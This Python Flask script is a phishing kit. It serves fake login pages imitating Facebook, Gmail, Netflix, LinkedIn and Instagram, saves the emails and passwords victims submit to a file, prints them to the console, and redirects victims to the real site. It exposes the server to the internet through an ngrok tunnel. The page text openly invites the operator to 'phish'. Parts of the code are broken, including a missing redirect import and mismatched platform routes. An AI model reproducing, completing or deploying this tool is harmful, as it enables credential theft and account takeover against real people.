import os
import threading
import time
import json
from flask import Flask, request, render_template_string
import requests
from bs4 import BeautifulSoup
from pyngrok import ngrok

# Configuration
CREDENTIALS_FILE = "harvested_credentials.txt"

# Social Media Platforms Configuration
PLATFORMS = {
    "1": {
        "name": "Facebook",
        "url": "https://www.facebook.com/login/",
        "template": """
        <html>
            <body>
                <form action="/facebook" method="post">
                    <input type="text" name="email" placeholder="Email or Phone">
                    <input type="password" name="password" placeholder="Password">
                    <button type="submit">Log In</button>
                </form>
            </body>
        </html>
        """
    },
    "2": {
        "name": "Gmail",
        "url": "https://accounts.google.com/signin/v2/identifier?service=mail&passive=true&rm=false&continue=https%3A%2F%2Fmail.google.com%2Fmail%2F&ss=1&scc=1&ltmpl=default&ltmplcache=2&emr=1#identifier",
        "template": """
        <html>
            <body>
                <form action="/gmail" method="post">
                    <input type="text" name="email" placeholder="Email">
                    <input type="password" name="password" placeholder="Password">
                    <button type="submit">Sign In</button>
                </form>
            </body>
        </html>
        """
    },
    "3": {
        "name": "Netflix",
        "url": "https://www.netflix.com/login",
        "template": """
        <html>
            <body>
                <form action="/netflix" method="post">
                    <input type="text" name="email" placeholder="Email">
                    <input type="password" name="password" placeholder="Password">
                    <button type="submit">Sign In</button>
                </form>
            </body>
        </html>
        """
    },
    "4": {
        "name": "LinkedIn",
        "url": "https://www.linkedin.com/uas/login",
        "template": """
        <html>
            <body>
                <form action="/linkedin" method="post">
                    <input type="text" name="email" placeholder="Email or Phone">
                    <input type="password" name="password" placeholder="Password">
                    <button type="submit">Sign In</button>
                </form>
            </body>
        </html>
        """
    },
    "5": {
        "name": "Instagram",
        "url": "https://www.instagram.com/accounts/login/",
        "template": """
        <html>
            <body>
                <form action="/instagram" method="post">
                    <input type="text" name="username" placeholder="Phone number, username, or email">
                    <input type="password" name="password" placeholder="Password">
                    <button type="submit">Log In</button>
                </form>
            </body>
        </html>
        """
    }
}

# Flask App
app = Flask(__name__)

# Main Page with Platform Selection
@app.route("/")
def index():
    platform_options = "\n".join(
        f"{i}: {PLATFORMS[i]['name']}"
        for i in PLATFORMS
    )
    return f"""
    <html>
        <body>
            <h2>Select a platform to phish:</h2>
            <form action="/select_platform" method="post">
                <select name="platform">
                    {platform_options}
                </select>
                <button type="submit">Start Phishing</button>
            </form>
        </body>
    </html>
    """

# Platform Selection Handler
@app.route("/select_platform", methods=["POST"])
def select_platform():
    platform = request.form.get("platform")
    if platform in PLATFORMS:
        return render_template_string(PLATFORMS[platform]["template"])
    return "Invalid Platform", 404

# Credential Capture Handler
@app.route("/<platform>", methods=["POST"])
def capture_credentials(platform):
    if platform in PLATFORMS:
        email = request.form.get("email") or request.form.get("username")
        password = request.form.get("password")

        if email and password:
            # Save credentials to file
            with open(CREDENTIALS_FILE, "a") as f:
                f.write(f"{PLATFORMS[platform]['name']}:{email}:{password}\n")

            # Display in terminal
            print(f"[+] Captured {PLATFORMS[platform]['name']} credentials - Email: {email}, Password: {password}")

            # Redirect to real login page
            return redirect(PLATFORMS[platform]["url"])
    return "Invalid Platform", 404

# Real-time credential display
def display_credentials():
    while True:
        try:
            with open(CREDENTIALS_FILE, "r") as f:
                print("\n" + "="*50)
                print("Captured Credentials:")
                print("-"*50)
                print(f.read())
                print("="*50 + "\n")
            time.sleep(5)
        except FileNotFoundError:
            time.sleep(5)

# Ngrok / Servio.net Tunnel Setup
def setup_tunnel():
    # Try ngrok first
    try:
        public_url = ngrok.connect(5000).public_url
        print(f"[*] Phishing server available at: {public_url}")
        return public_url
    except:
        # Fall back to servio.net if ngrok fails
        try:
            servio_url = requests.get("https://servio.net/").json()["url"]
            print(f"[*] Phishing server available at: {servio_url}")
            return servio_url
        except:
            print("[!] Error setting up tunnel. Please check your internet connection.")
            return None

# Main function
def main():
    # Start credential display thread
    display_thread = threading.Thread(target=display_credentials)
    display_thread.daemon = True
    display_thread.start()

    # Setup tunnel
    tunnel_url = setup_tunnel()

    if tunnel_url:
        # Print the platforms
        print("Select a platform to phish:")
        for i in PLATFORMS:
            print(f"{i}: {PLATFORMS[i]['name']}")

        # Ask the user to select a platform
        while True:
            platform = input("Enter the number of the platform you want to phish: ")

            # Check if the platform is valid
            if platform in PLATFORMS:
                break
            print("Invalid platform. Please try again.")

        # Start the phishing server
        app.run(host="0.0.0.0", port=5000, debug=False)

# Start the phishing server
if __name__ == "__main__":
    # Create credentials file if it doesn't exist
    if not os.path.exists(CREDENTIALS_FILE):
        open(CREDENTIALS_FILE, "w").close()

    main()
